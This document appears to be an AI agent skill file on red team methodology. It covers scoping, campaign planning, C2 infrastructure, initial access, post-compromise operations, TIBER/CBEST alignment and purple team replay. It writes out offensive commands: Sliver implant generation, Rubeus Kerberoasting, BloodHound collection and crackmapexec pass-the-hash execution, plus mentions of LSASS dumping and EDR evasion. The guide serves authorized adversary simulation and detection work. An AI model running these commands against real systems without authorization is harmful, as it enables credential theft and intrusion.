---
name: red-team-methodology
description: >
  Red team vs pentest differences, assumed breach model, adversary simulation,
  objective-based testing, TIBER/CBEST frameworks, purple team integration,
  C2 infrastructure setup, campaign planning. Use when planning or executing
  red team operations.
---

# Red Team Methodology

## Purpose

Plan and execute red team operations that simulate realistic adversary
behavior to test an organization's detection and response capabilities.
This skill covers the differences between red teaming and penetration
testing, objective-based campaign planning, C2 infrastructure design,
adversary emulation, and purple team integration.

## Prerequisites

- Engagement authorization at executive level (CISO/CTO signed)
- Trusted agent identified within target organization
- Red team operator experience (beyond standard pentesting)
- C2 framework proficiency (Cobalt Strike, Sliver, Mythic, or Havoc)
- Infrastructure for C2, phishing, and payload hosting
- Threat intelligence on adversaries relevant to the target
- Understanding of TIBER-EU or CBEST frameworks (if applicable)

## Core Workflow

### Phase 1 -- Red Team vs Penetration Test Scoping

Understand the fundamental differences before planning.

| Aspect             | Penetration Test              | Red Team Operation            |
|--------------------|-------------------------------|-------------------------------|
| Goal               | Find vulnerabilities          | Test detection and response   |
| Scope              | Defined target list           | Objective-based, broad scope  |
| Knowledge          | Defenders usually aware       | Defenders typically unaware   |
| Duration           | 1-4 weeks                     | 4-12 weeks                    |
| Stealth            | Not prioritized               | Critical requirement          |
| Success metric     | Vulnerabilities found         | Objectives achieved undetected|
| Reporting focus    | Technical findings            | Detection gaps, TTPs used     |
| Rules of Engagement| System-specific               | Objective-specific            |

**When to recommend red team over pentest:**
- Organization has mature security program (SOC, SIEM, EDR deployed)
- Need to validate detection and response, not find vulnerabilities
- Executive leadership wants realistic adversary simulation
- Regulatory requirement (TIBER, CBEST, AASE)

### Phase 2 -- Campaign Planning

Define objectives, adversary profile, and operational plan.

1. **Define objectives (not targets):**
   ```
   Example objectives:
   - Obtain access to customer PII database
   - Demonstrate ability to modify financial transaction records
   - Achieve domain admin from external with no prior access
   - Exfiltrate intellectual property from R&D network segment
   - Compromise CI/CD pipeline and inject code into production
   ```

2. **Select adversary profile:**
   ```
   Based on threat intelligence, emulate a relevant threat actor:
   - APT group known to target the industry
   - Financially motivated cybercriminal group
   - Insider threat scenario
   - Supply chain compromise actor

   Map selected adversary to MITRE ATT&CK:
   - Which techniques does this adversary use?
   - What tools are in their arsenal?
   - What is their typical kill chain?
   ```

3. **Operational planning:**
   ```
   Campaign timeline:
   Week 1-2:  Reconnaissance and infrastructure setup
   Week 3-4:  Initial access attempts
   Week 5-6:  Establish foothold and internal recon
   Week 7-8:  Privilege escalation and lateral movement
   Week 9-10: Objective completion
   Week 11-12: Cleanup, reporting, purple team replay

   Communication plan:
   - Trusted agent check-ins: weekly
   - Emergency deconfliction: phone call to trusted agent
   - Evidence collection: continuous, timestamped
   ```

### Phase 3 -- C2 Infrastructure Setup

Build resilient, covert command and control infrastructure.

```bash
# Redirector setup (Apache mod_rewrite on VPS)
# Separate C2 server from redirectors
# Use cloud providers and CDNs for domain fronting where legal

# Infrastructure layout:
# Internet -> Redirector(s) -> C2 Server -> Operator Workstation
#
# Redirector 1: HTTPS (short-haul, interactive)
# Redirector 2: DNS (long-haul, low-and-slow)

# Domain setup
# Register aged domains (or buy expired domains with reputation)
# Configure SSL certificates (Let's Encrypt)
# Set up categorization (check domain category before use)

# Cobalt Strike example
# Generate Malleable C2 profile matching legitimate traffic
./teamserver <ip> <password> malleable_profile.profile

# Sliver example
sliver > generate --mtls redirector1.com --skip-symbols \
         --os windows --arch amd64 --format exe

# DNS C2 setup
# Configure NS records pointing to your DNS C2 server
# ns1.c2domain.com -> C2_SERVER_IP
```

**Infrastructure OPSEC checklist:**
- [ ] Redirectors separate from C2 servers
- [ ] Domains categorized as legitimate (business, technology)
- [ ] SSL certificates valid and matching expected patterns
- [ ] C2 traffic mimics legitimate application traffic
- [ ] Kill switch configured (can shut down all C2 instantly)
- [ ] No attribution back to operator identity
- [ ] Logging enabled for all infrastructure components

### Phase 4 -- Initial Access

Gain entry to the target environment using adversary-realistic methods.

```bash
# Phishing (most common initial access)
# Build convincing pretext aligned with adversary profile
gophish  # Configure campaign, template, landing page

# Payload development
# Use language and format matching adversary (macro, HTA, ISO, LNK)
# Implement AV/EDR evasion appropriate to adversary sophistication

# Alternative initial access vectors:
# - External service exploitation (VPN, web app, mail server)
# - Supply chain compromise simulation
# - Physical access (if in scope)
# - Credential stuffing with leaked credentials
# - Wireless attack from parking lot

# Assumed breach alternative
# Start from internal position (reduces cost, focuses on D&R)
# Receive a workstation, standard user account, or implant placement
```

### Phase 5 -- Post-Compromise Operations

Move through the environment toward objectives while evading detection.

```bash
# Situational awareness (low noise)
whoami /all
net user /domain
nltest /dclist:
systeminfo
ipconfig /all
arp -a

# Credential harvesting
# Use techniques matching adversary profile
# Kerberoasting, AS-REP Roasting, LSASS dump, SAM dump
rubeus.exe kerberoast /outfile:hashes.txt

# Privilege escalation
# Seek path to domain admin or objective-specific privileges
# Use BloodHound for attack path identification
bloodhound-python -c All -d domain.local -u user -p pass -ns DC_IP

# Lateral movement
# Match adversary TTPs: RDP, WMI, PSExec, DCOM, WinRM
# Avoid detection: use native tools, vary techniques
crackmapexec smb targets -u admin -H NTLM_HASH --exec-method wmiexec

# Persistence
# Establish multiple persistence mechanisms
# Vary mechanisms across systems for resilience
# Golden ticket, skeleton key, SID history, scheduled tasks
```

### Phase 6 -- TIBER/CBEST Framework Alignment

For regulated industries, align with formal red team frameworks.

**TIBER-EU (Threat Intelligence-Based Ethical Red Teaming):**
```
Phase 1: Generic Threat Landscape (GTL)
- Threat intelligence provider assesses threat landscape for sector

Phase 2: Targeted Threat Intelligence (TTI)
- Specific threat intelligence on target organization
- Adversary profiles and attack scenarios developed

Phase 3: Red Team Test
- Execute scenarios from TTI
- Minimum 12-week active testing period
- Test people, processes, and technology

Phase 4: Closure
- Red team report with TTPs used
- Blue team report with detection/response assessment
- Replay workshop (purple team exercise)
- Remediation plan
```

**CBEST (UK financial sector):**
```
Similar to TIBER but specific to UK financial institutions:
- Threat intelligence phase (accredited TI provider)
- Penetration testing phase (accredited red team)
- Closure and remediation
- Regulated by Bank of England / PRA / FCA
```

### Phase 7 -- Purple Team Integration

Convert red team findings into defensive improvements.

```
Purple team replay process:
1. Red team presents each TTP used chronologically
2. Blue team shows what was detected (and what was missed)
3. Jointly identify detection gaps
4. Develop or tune detection rules together
5. Re-test after blue team implements improvements

Detection engineering from red team findings:
- For each undetected technique, create a detection rule
- Map detections to MITRE ATT&CK data sources
- Validate detections against the red team's exact TTPs
- Document detection logic for SOC playbooks
```

**Purple team exercise template:**
```
Technique: T1558.003 Kerberoasting
Red Team Action: Requested TGS tickets for service accounts
Tool Used: Rubeus
Command: rubeus.exe kerberoast
Timestamp: 2024-01-15 14:30 UTC
Detected: No
Expected Data Source: Event ID 4769 (Kerberos Service Ticket Operation)
Gap: No alert for high-volume TGS requests from single host
Fix: Create SIEM rule for >10 TGS requests in 5 minutes from one source
Retest: Scheduled for 2024-02-01
```

## Quick Reference

| Operation Phase      | Key Activities                     | MITRE ATT&CK Tactics      |
|----------------------|------------------------------------|----------------------------|
| Recon                | OSINT, target profiling            | TA0043 Reconnaissance      |
| Infrastructure       | C2 setup, domain prep             | TA0042 Resource Development|
| Initial Access       | Phishing, exploitation             | TA0001 Initial Access      |
| Establish Foothold   | Implant deployment, persistence    | TA0003 Persistence         |
| Internal Recon       | AD enumeration, network mapping    | TA0007 Discovery           |
| Privilege Escalation | Credential theft, exploit privesc  | TA0004 Priv Escalation     |
| Lateral Movement     | RDP, WMI, PSExec, DCOM            | TA0008 Lateral Movement    |
| Objective Completion | Data access, exfil demonstration   | TA0009/TA0010 Collect/Exfil|

| C2 Framework   | Language | Key Feature                    | License      |
|----------------|----------|--------------------------------|--------------|
| Cobalt Strike   | Java     | Malleable C2, mature ecosystem | Commercial   |
| Sliver          | Go       | Implant generation, open source| Open source  |
| Mythic          | Python   | Modular, multiple agents       | Open source  |
| Havoc           | C/C++    | Modern UI, BOF support         | Open source  |
| Brute Ratel     | C/C++    | EDR evasion focused            | Commercial   |

## Constraints

- Executive-level authorization is mandatory; standard pentest auth is insufficient
- Trusted agent must be identified for deconfliction
- Emergency stop procedures must be defined and tested before campaign start
- Never target systems explicitly excluded from scope
- Immediately report any accidental access to real sensitive data
- C2 infrastructure must be fully dismantled after engagement
- All implants and persistence must be removed and verified
- Evidence must be stored encrypted and handled per engagement agreement
- Red team must not interfere with actual security incidents
- Legal review of all social engineering pretexts before execution
- Comply with local laws regarding interception, impersonation, and access
